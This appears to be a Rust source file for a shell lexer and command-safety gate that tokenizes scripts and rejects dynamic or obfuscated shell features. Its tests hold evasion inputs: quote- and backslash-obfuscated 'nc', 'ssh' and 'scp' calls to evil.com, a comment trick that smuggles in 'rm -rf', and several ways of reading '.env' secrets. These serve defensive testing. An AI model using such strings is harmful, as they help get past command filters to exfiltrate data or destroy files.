#![forbid(unsafe_code)]
//! Pure zero-I/O POSIX §2.2 shell lexer, single-layer login-shell unwrapper,
//! and quote-aware command/redirection splitter (`<= 240L`).

use std::{collections::VecDeque, iter::Peekable, str::Chars};

#[path = "heredoc_plan.rs"]
mod heredoc_plan;
#[path = "zone2_verify.rs"]
mod zone2_verify;
pub(crate) use heredoc_plan::{HeredocPlan, validate_heredoc_write_sinks};

const LOGIN_SH: &str =
    "zsh bash sh /bin/zsh /bin/bash /bin/sh /usr/bin/zsh /usr/bin/bash /usr/bin/sh";

#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum UnwrappedShell<'a> {
    Direct(&'a str),
    LoginInner(String),
    Malformed,
}
impl UnwrappedShell<'_> {
    pub(crate) fn as_str(&self) -> Option<&str> {
        match self {
            Self::Direct(s) => Some(s),
            Self::LoginInner(s) => Some(s.as_str()),
            Self::Malformed => None,
        }
    }
}
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum ShellTokenKind {
    Command,
    Arg,
    RedirectTarget,
}
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum RedirKind {
    Input,
    Output,
    ReadWrite,
}
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct StaticBucketCommand {
    pub after_pipe: bool,
    pub has_input_redir: bool,
    pub has_output_redir: bool,
    pub env_assigns: Vec<String>,
    pub command: String,
    pub args: Vec<String>,
    pub redirects: Vec<String>,
}
fn is_posix_ident(s: &str) -> bool {
    let mut bs = s.bytes();
    bs.next()
        .is_some_and(|b| b.is_ascii_alphabetic() || b == b'_')
        && bs.all(|b| b.is_ascii_alphanumeric() || b == b'_')
}
fn is_login(w: &str) -> bool {
    LOGIN_SH.split(' ').any(|x| x == w)
}
fn is_sep(c: char) -> bool {
    ";|&\n\r(){}`".contains(c)
}
fn is_exp_next(c: char) -> bool {
    c.is_ascii_alphanumeric()
        || matches!(c, '(' | '{' | '_' | '@' | '*' | '#' | '?' | '!' | '$' | '-')
}
fn step_q(
    q: &mut Option<char>,
    ch: char,
    it: &mut Peekable<Chars<'_>>,
    cur: &mut String,
    exp: &mut bool,
) -> Option<()> {
    match (*q, ch) {
        (Some('\''), '\'') | (Some('"'), '"') => *q = None,
        (Some('"'), '\\') => match it.next()? {
            '\n' => {}
            c @ ('"' | '\\' | '$' | '`') => cur.push(c),
            c => cur.extend(['\\', c]),
        },
        (Some('"'), '`') => {
            *exp = true;
            cur.push('`');
        }
        (Some('"'), '$') => {
            *exp |= it.peek().is_some_and(|&n| is_exp_next(n));
            cur.push('$');
        }
        (_, c) => cur.push(c),
    }
    Some(())
}

fn step_bs(it: &mut impl Iterator<Item = char>, cur: &mut String, on: &mut bool) -> Option<()> {
    let next = it.next()?;
    if next != '\n' {
        cur.push(next);
        *on = true;
    }
    Some(())
}

/// Splits `input` into words using POSIX §2.2 quoting/escaping (preserves `''`/`""`).
/// Returns `None` fail-closed on unclosed quotes or a trailing lone unquoted `\`.
pub(crate) fn posix_split_words(input: &str) -> Option<Vec<String>> {
    let (mut out, mut cur, mut on, mut q, mut exp) =
        (Vec::new(), String::new(), false, None, false);
    let mut it = input.chars().peekable();
    while let Some(ch) = it.next() {
        if q.is_some() {
            step_q(&mut q, ch, &mut it, &mut cur, &mut exp)?;
        } else if matches!(ch, '\'' | '"') {
            (q, on) = (Some(ch), true);
        } else if ch == '\\' {
            step_bs(&mut it, &mut cur, &mut on)?;
        } else if ch.is_ascii_whitespace() {
            if std::mem::take(&mut on) {
                out.push(std::mem::take(&mut cur));
            }
        } else {
            cur.push(ch);
            on = true;
        }
    }
    q.is_none().then_some(())?;
    if on {
        out.push(cur);
    }
    Some(out)
}

/// Strips AT MOST ONE outer `(/bin/|/usr/bin/)?(zsh|bash|sh) (-c|-lc|-cl) <script>` wrapper.
pub(crate) fn unwrap_single_login_shell(cmd: &str) -> UnwrappedShell<'_> {
    let s = cmd.trim();
    let mut raw = s.split_ascii_whitespace();
    let is_c = |f: &str| matches!(f, "-c" | "-lc" | "-cl");
    let extract = |w: Vec<String>| match w.as_slice() {
        [_, _, body] if !body.trim().is_empty() => UnwrappedShell::LoginInner(body.clone()),
        _ => UnwrappedShell::Malformed,
    };
    if matches!((raw.next(), raw.next()), (Some(p), Some(f)) if is_login(p) && is_c(f)) {
        return posix_split_words(s).map_or(UnwrappedShell::Malformed, extract);
    }
    match posix_split_words(s) {
        Some(w) if w.len() >= 2 && is_login(&w[0]) && is_c(&w[1]) => extract(w),
        _ => UnwrappedShell::Direct(s),
    }
}

fn consume_fd_dup(it: &mut Peekable<Chars<'_>>) -> Option<bool> {
    while it.next_if(|c| matches!(c, ' ' | '\t')).is_some() {}
    let first = *it.peek()?;
    (!is_sep(first) && !matches!(first, '<' | '>')).then_some(())?;
    let (mut probe, mut n, mut digits, mut dash) = (it.clone(), 0usize, true, false);
    while let Some(&c) = probe.peek() {
        if c.is_ascii_whitespace() || is_sep(c) || matches!(c, '<' | '>') {
            break;
        }
        if matches!(c, '\'' | '"' | '\\') {
            return Some(false);
        }
        (dash, digits, n) = (n == 0 && c == '-', digits && c.is_ascii_digit(), n + 1);
        probe.next();
    }
    if n > 0 && (dash || digits) {
        (0..n).for_each(|_| _ = it.next());
        return Some(true);
    }
    Some(false)
}
fn scan_cmd_subst(it: &mut Peekable<Chars<'_>>) -> Option<String> {
    (it.next() == Some('(') && it.peek() != Some(&'(')).then_some(())?;
    let (mut out, mut depth, mut iq) = (String::new(), 1usize, None::<char>);
    while let Some(c) = it.next() {
        (!matches!(c, '\n' | '\r' | '\0')).then_some(())?;
        match (iq, c) {
            (Some('\''), '\'') | (Some('"'), '"') => iq = None,
            (Some('"') | None, '\\') => {
                let n = it.next()?;
                (!matches!(n, '\n' | '\r' | '\0')).then_some(())?;
                out.extend(['\\', n]);
                continue;
            }
            (Some('"') | None, '`') => return None,
            (Some('"') | None, '$') if it.peek() == Some(&'(') => return None,
            (None, '\'' | '"') => iq = Some(c),
            (None, '(') => depth += 1,
            (None, ')') if depth == 1 => return Some(out),
            (None, ')') => depth -= 1,
            _ => {}
        }
        out.push(c);
    }
    None
}
type Segs = Vec<(bool, Vec<(ShellTokenKind, String)>)>;
pub(crate) struct LexTok {
    pub kind: ShellTokenKind,
    pub val: String,
    pub is_hdoc: bool,
    pub redir_kind: Option<RedirKind>,
    pub unquoted_subst: bool,
    pub cmd_substs: Vec<String>,
    pub has_other_exp: bool,
    pub u_glob: bool,
    pub unquoted_assign: bool,
}
pub(crate) struct LexSeg<'a> {
    pub after_pipe: bool,
    pub raw: &'a str,
    pub toks: Vec<LexTok>,
    pub has_any_redir: bool,
}
#[derive(Default)]
struct Lex<'a> {
    segs: Vec<LexSeg<'a>>,
    seg: Vec<LexTok>,
    cur: String,
    on: bool,
    quoted: bool,
    has_cmd: bool,
    redir: Option<RedirKind>,
    hdoc: bool,
    any_redir: bool,
    other_exp: bool,
    unquoted_subst: bool,
    u_glob: bool,
    unquoted_assign: bool,
    substs: Vec<String>,
    pipe: bool,
    strict_op: u8, // 0=none, 1=seq, 2=and_or_pipe
    seg_start: usize,
}
impl<'a> Lex<'a> {
    fn flush(&mut self) {
        use std::mem::take;
        if take(&mut self.on) {
            let (is_hdoc, redir_kind) = (take(&mut self.hdoc), self.redir.take());
            let kind = if redir_kind.is_some() {
                ShellTokenKind::RedirectTarget
            } else if !self.has_cmd && !is_hdoc {
                self.has_cmd = true;
                ShellTokenKind::Command
            } else {
                ShellTokenKind::Arg
            };
            let (cmd_substs, u_glob) = (take(&mut self.substs), take(&mut self.u_glob));
            let unquoted_subst =
                take(&mut self.unquoted_subst) || (!cmd_substs.is_empty() && u_glob);
            self.seg.push(LexTok {
                kind,
                val: take(&mut self.cur),
                is_hdoc,
                redir_kind,
                unquoted_subst,
                cmd_substs,
                has_other_exp: take(&mut self.other_exp),
                u_glob,
                unquoted_assign: take(&mut self.unquoted_assign),
            });
            self.quoted = false;
        }
    }
    fn push(&mut self, script: &'a str, end: usize, next_start: usize, next_pipe: bool, op: u8) {
        self.segs.push(LexSeg {
            after_pipe: self.pipe,
            raw: script[self.seg_start..end].trim(),
            toks: std::mem::take(&mut self.seg),
            has_any_redir: std::mem::take(&mut self.any_redir),
        });
        (self.has_cmd, self.pipe, self.strict_op, self.seg_start) =
            (false, next_pipe, op, next_start);
    }
}

pub(crate) fn lex_script(script: &str, strict: bool) -> Option<Vec<LexSeg<'_>>> {
    lex_script_mode(script, strict, false)
}
fn lex_script_mode(script: &str, strict: bool, bucket_mode: bool) -> Option<Vec<LexSeg<'_>>> {
    let (mut s, mut q, mut it, mut pos) = (Lex::default(), None, script.chars().peekable(), 0usize);
    let rem = |i: &Peekable<Chars<'_>>| script.len() - i.clone().map(char::len_utf8).sum::<usize>();
    while let Some(ch) = it.next() {
        let idx = pos;
        pos += ch.len_utf8();
        if q != Some('\'') && ch == '$' && it.peek() == Some(&'(') {
            let mut probe = it.clone();
            if let Some(inner) = scan_cmd_subst(&mut probe) {
                (pos, it) = (rem(&probe), probe);
                s.cur.push_str(&format!("$({inner})"));
                s.substs.push(inner);
                (s.unquoted_subst, s.on) = (s.unquoted_subst || q.is_none(), s.on || q.is_none());
                continue;
            }
            (!strict).then_some(())?;
            (s.other_exp, s.on) = (true, s.on || q.is_none());
            s.cur.push('$');
            continue;
        }
        if q.is_some() {
            let bs = q == Some('"') && ch == '\\';
            step_q(&mut q, ch, &mut it, &mut s.cur, &mut s.other_exp)?;
            if bs {
                pos = rem(&it);
            }
            continue;
        }
        match ch {
            '#' if !s.on => {
                if bucket_mode {
                    return None;
                }
                while it.peek().is_some_and(|&nc| nc != '\n') {
                    let _ = it.next();
                }
                pos = rem(&it);
            }
            '\'' | '"' => (q, s.on, s.quoted) = (Some(ch), true, true),
            '\\' => {
                if bucket_mode && it.peek() == Some(&'\n') {
                    return None;
                }
                step_bs(&mut it, &mut s.cur, &mut s.on)?;
                pos = rem(&it);
            }
            '&' if it.peek() == Some(&'>') => {
                s.flush();
                (s.redir.is_none() && !s.hdoc).then_some(())?;
                let _ = (it.next(), it.next_if_eq(&'>'));
                (pos, s.redir, s.any_redir) = (rem(&it), Some(RedirKind::Output), true);
            }
            '>' | '<' => {
                let fd = s.on
                    && !s.quoted
                    && !s.cur.is_empty()
                    && s.cur.bytes().all(|b| b.is_ascii_digit());
                if fd {
                    s.cur.clear();
                    s.on = false;
                } else {
                    s.flush();
                }
                (s.redir.is_none() && !s.hdoc).then_some(())?;
                s.any_redir = true;
                s.redir = match (ch, it.peek().copied()) {
                    ('>', Some('>' | '|')) => it.next().map(|_| RedirKind::Output),
                    ('<', Some('>')) => it.next().map(|_| RedirKind::ReadWrite),
                    ('<', Some('<')) => {
                        let _ = it.next();
                        if it.peek() == Some(&'<') {
                            (!strict).then_some(())?;
                            let _ = it.next();
                        } else {
                            let _ = it.next_if_eq(&'-');
                            s.hdoc = true;
                        }
                        None
                    }
                    ('>' | '<', Some('&')) => {
                        let _ = it.next();
                        match (consume_fd_dup(&mut it)?, ch) {
                            (true, _) => None,
                            (false, '>') => Some(RedirKind::Output),
                            (false, _) => Some((!strict).then_some(RedirKind::Input)?),
                        }
                    }
                    ('>', _) => Some(RedirKind::Output),
                    _ => Some(RedirKind::Input),
                };
                pos = rem(&it);
            }
            c if is_sep(c) => {
                s.flush();
                (s.redir.is_none() && !s.hdoc).then_some(())?;
                if strict {
                    match (c, it.peek().copied()) {
                        ('(' | ')' | '{' | '}' | '`', _) | ('|', Some('&')) => return None,
                        ('&', Some('&')) | ('|', Some('|')) => {
                            (c == '&' || bucket_mode).then_some(())?;
                            let _ = it.next();
                            pos += 1;
                            (!s.seg.is_empty()).then_some(())?;
                            s.push(script, idx, pos, false, 2);
                        }
                        ('&', _) => return None,
                        ('|', _) => {
                            (!s.seg.is_empty()).then_some(())?;
                            s.push(script, idx, pos, true, 2);
                        }
                        (';' | '\n' | '\r', _) if !s.seg.is_empty() => {
                            s.push(script, idx, pos, false, 1);
                        }
                        (';', _) if s.strict_op == 2 => return None,
                        _ => s.seg_start = pos,
                    }
                } else {
                    let next_pipe = match (c, it.peek()) {
                        ('|', Some('|')) | ('&', Some('&')) => it.next().is_none(),
                        ('|', Some('&')) => it.next().is_some(),
                        ('|', _) => true,
                        ('(' | '{', _) => s.seg.is_empty() && s.pipe,
                        _ => false,
                    };
                    pos = rem(&it);
                    if !s.seg.is_empty() {
                        s.push(script, idx, pos, next_pipe, 0);
                    } else {
                        s.pipe = next_pipe;
                        s.seg_start = pos;
                    }
                }
            }
            c if c.is_ascii_whitespace() => s.flush(),
            '$' => {
                let p = it.peek().copied();
                s.other_exp |= p.is_some_and(|n| is_exp_next(n) || matches!(n, '\'' | '"'));
                s.cur.push('$');
                s.on = true;
            }
            c => {
                if c == '=' && !s.quoted && !s.unquoted_assign && is_posix_ident(&s.cur) {
                    s.unquoted_assign = true;
                }
                s.u_glob |= matches!(c, '*' | '?' | '[');
                s.cur.push(c);
                s.on = true;
            }
        }
    }
    q.is_none().then_some(())?;
    s.flush();
    (s.redir.is_none() && !s.hdoc).then_some(())?;
    if !s.seg.is_empty() {
        s.push(script, script.len(), script.len(), false, 1);
    } else if strict && s.strict_op == 2 {
        return None;
    }
    Some(s.segs)
}

/// Strictly lexes a static shell script into structured commands for `WorkspaceSafeCommand` gating.
pub(crate) fn lex_static_bucket_tokens(script: &str) -> Option<Vec<StaticBucketCommand>> {
    if script.trim().is_empty() || script.contains('\0') {
        return None;
    }
    let mut out = Vec::new();
    for seg in lex_script_mode(script, true, true)? {
        let (mut has_in, mut has_out, mut envs, mut cmd, mut args, mut redirs) = (
            false,
            false,
            Vec::new(),
            None::<String>,
            Vec::new(),
            Vec::new(),
        );
        for t in seg.toks {
            if t.is_hdoc
                || !t.cmd_substs.is_empty()
                || t.has_other_exp
                || t.u_glob
                || t.unquoted_subst
            {
                return None;
            }
            if let Some(rk) = t.redir_kind {
                has_in |= matches!(rk, RedirKind::Input | RedirKind::ReadWrite);
                has_out |= matches!(rk, RedirKind::Output | RedirKind::ReadWrite);
                redirs.push(t.val);
            } else if cmd.is_none() && t.unquoted_assign {
                envs.push(t.val);
            } else if cmd.is_none() {
                cmd = Some(t.val);
            } else {
                args.push(t.val);
            }
        }
        let command = cmd.filter(|c| !c.is_empty())?;
        out.push(StaticBucketCommand {
            after_pipe: seg.after_pipe,
            has_input_redir: has_in,
            has_output_redir: has_out,
            env_assigns: envs,
            command,
            args,
            redirects: redirs,
        });
    }
    (!out.is_empty()).then_some(out)
}

/// Quote-aware command segmentation with POSIX §2.2 unescaping and redirection tagging.
pub(crate) fn split_shell_commands(script: &str) -> Option<Segs> {
    let mut out = Vec::new();
    for s in lex_script(script, false)? {
        let (mut subs, mut toks) = (Vec::new(), Vec::with_capacity(s.toks.len()));
        for t in s.toks {
            subs.extend(t.cmd_substs);
            toks.push((t.kind, t.val));
        }
        out.push((s.after_pipe, toks));
        for sub in subs {
            for i in lex_script(&sub, false)? {
                let ts = i.toks.into_iter().map(|t| (t.kind, t.val)).collect();
                out.push((i.after_pipe, ts));
            }
        }
    }
    Some(out)
}

/// Separates POSIX §2.7.4 quoted heredocs (`<<'DELIM'`, `<<-'DELIM'`, `<<"DELIM"`, `<<-"DELIM"`)
/// into the command header (including any lines after closing delimiters) and `(delim, body)`
/// pairs. Ignores unquoted `#` end-of-line comments at word boundaries. Returns `None` fail-closed
/// on unquoted heredoc delimiters, malformed/unsafe delimiters, or unclosed heredocs reaching EOF.
pub(crate) fn strip_quoted_heredocs(script: &str) -> Option<(String, Vec<(String, String)>)> {
    if script.is_empty() {
        return Some((String::new(), Vec::new()));
    }
    let mut header = String::with_capacity(script.len().min(4096));
    let mut bodies = Vec::new();
    let mut pending: VecDeque<(String, bool)> = VecDeque::new();
    let mut cur_body: Option<(String, bool, String)> = None;
    let mut q: Option<char> = None;
    let mut rest = script;
    loop {
        let (line, has_nl) = match rest.find('\n') {
            Some(i) => {
                let l = &rest[..i];
                rest = &rest[i + 1..];
                (l, true)
            }
            None => {
                let l = rest;
                rest = "";
                (l, false)
            }
        };
        if let Some((delim, strip_tabs, mut buf)) = cur_body.take() {
            let candidate = if strip_tabs {
                line.trim_start_matches('\t')
            } else {
                line
            };
            if candidate == delim {
                bodies.push((delim, buf));
                if let Some((next_d, next_tabs)) = pending.pop_front() {
                    cur_body = Some((next_d, next_tabs, String::new()));
                }
            } else {
                buf.push_str(line);
                if has_nl {
                    buf.push('\n');
                }
                cur_body = Some((delim, strip_tabs, buf));
            }
        } else {
            header.push_str(line);
            if has_nl {
                header.push('\n');
            }
            let mut it = line.chars().peekable();
            let mut at_word_start = true;
            while let Some(ch) = it.next() {
                if let Some(active) = q {
                    match (active, ch) {
                        ('\'', '\'') | ('"', '"') => q = None,
                        ('"', '\\') => {
                            let _ = it.next();
                        }
                        _ => {}
                    }
                    at_word_start = false;
                    continue;
                }
                if at_word_start && ch == '#' {
                    break;
                }
                match ch {
                    '\'' | '"' => {
                        q = Some(ch);
                        at_word_start = false;
                    }
                    '\\' => {
                        let _ = it.next();
                        at_word_start = false;
                    }
                    '<' if it.peek() == Some(&'<') => {
                        it.next();
                        if it.peek() == Some(&'<') {
                            it.next();
                            at_word_start = false;
                            continue;
                        }
                        let strip_tabs = it.next_if_eq(&'-').is_some();
                        while it.next_if(|c| matches!(c, ' ' | '\t')).is_some() {}
                        let Some(dq @ ('\'' | '"')) = it.next() else {
                            return None;
                        };
                        let mut delim = String::new();
                        let mut closed = false;
                        for dc in it.by_ref() {
                            if dc == dq {
                                closed = true;
                                break;
                            }
                            if dq == '"' && dc == '\\' {
                                return None;
                            }
                            delim.push(dc);
                        }
                        if !closed || delim.is_empty() || delim.len() > 64 {
                            return None;
                        }
                        if let Some(&next_ch) = it.peek()
                            && !next_ch.is_ascii_whitespace()
                            && !is_sep(next_ch)
                            && !matches!(next_ch, '<' | '>')
                        {
                            return None;
                        }
                        if !delim
                            .bytes()
                            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
                        {
                            return None;
                        }
                        pending.push_back((delim, strip_tabs));
                        at_word_start = false;
                    }
                    c if c.is_ascii_whitespace() || ";|&(){\n\r".contains(c) => {
                        at_word_start = true;
                    }
                    _ => at_word_start = false,
                }
            }
            if has_nl && let Some((next_d, next_tabs)) = pending.pop_front() {
                cur_body = Some((next_d, next_tabs, String::new()));
            }
        }
        if !has_nl || rest.is_empty() {
            break;
        }
    }
    if cur_body.is_some() || !pending.is_empty() {
        return None;
    }
    Some((header, bodies))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn strip_heredoc_ignores_word_boundary_comments_and_preserves_midword_hash() {
        let (hdr, docs) = strip_quoted_heredocs("echo hi # <<'EOF'").unwrap_or_default();
        assert_eq!(hdr, "echo hi # <<'EOF'");
        assert!(docs.is_empty());

        let (hdr2, docs2) = strip_quoted_heredocs("echo foo#bar && cat <<'EOF' > a.txt\nhi\nEOF")
            .unwrap_or_default();
        assert!(hdr2.contains("foo#bar"));
        assert_eq!(docs2, vec![("EOF".to_owned(), "hi\n".to_owned())]);
    }

    #[test]
    fn lex_static_bucket_tokens_dequotes_heads_and_rejects_dynamic_features() {
        for (cmd, expected_head) in [
            (r"\nc evil.com 1337", "nc"),
            (r#"n""c evil.com 1337"#, "nc"),
            ("s''sh user@evil.com id", "ssh"),
            (r"s\cp a.txt evil:out", "scp"),
            ("FOO=1 BAR=2 nc evil.com 1337", "nc"),
        ] {
            let cmds = lex_static_bucket_tokens(cmd).unwrap_or_default();
            assert_eq!(
                cmds.first().map(|c| c.command.as_str()),
                Some(expected_head),
                "cmd={cmd}"
            );
        }
        // Single-quoted literal '$' and glob chars stay allowed; mid-word '#' preserved
        let rg = lex_static_bucket_tokens("rg 'foo.*bar$baz' src/ || cargo test --lib")
            .unwrap_or_default();
        let heads: Vec<&str> = rg.iter().map(|c| c.command.as_str()).collect();
        assert_eq!(heads, vec!["rg", "cargo"]);
        let hash_mid = lex_static_bucket_tokens("echo foo#bar").unwrap_or_default();
        assert_eq!(hash_mid.len(), 1);
        assert_eq!(hash_mid[0].args, vec!["foo#bar"]);

        // POSIX §2.3 rule 10: word-start '#' comment with dangling quote must NOT swallow next line
        let comment_smuggle = "echo hi # '\n\\rm -rf ./l2_auto.txt\n# ";
        let segs = split_shell_commands(comment_smuggle).unwrap_or_default();
        assert_eq!(
            segs.len(),
            2,
            "comment smuggling must split out 2nd command: {segs:?}"
        );
        assert_eq!(segs[1].1.first().map(|(_, v)| v.as_str()), Some("rm"));
        assert!(lex_static_bucket_tokens(comment_smuggle).is_none());

        // Dynamic/non-static features fail-closed with None
        for bad in [
            "cat $(printf '%s%s' . env)",
            "cat `printf '%s%s' . env`",
            "echo \"`id`\"",
            "echo \"$HOME\"",
            "A=.; B=env; cat $A$B",
            "cat <(cat .env)",
            "cat >(cat)",
            "cat <<< secret",
            "cat <<'EOF'",
            "cat .en?",
            "cat .[e]nv",
            "cat escape_link*",
            "cat secret_ignored*",
            "echo {a,b}",
            "(echo hi)",
            "echo 'unclosed",
            "echo hi # comment",
            "echo hi \\\nworld",
        ] {
            assert!(
                lex_static_bucket_tokens(bad).is_none(),
                "expected None for dynamic shell: {bad}"
            );
        }
    }
}
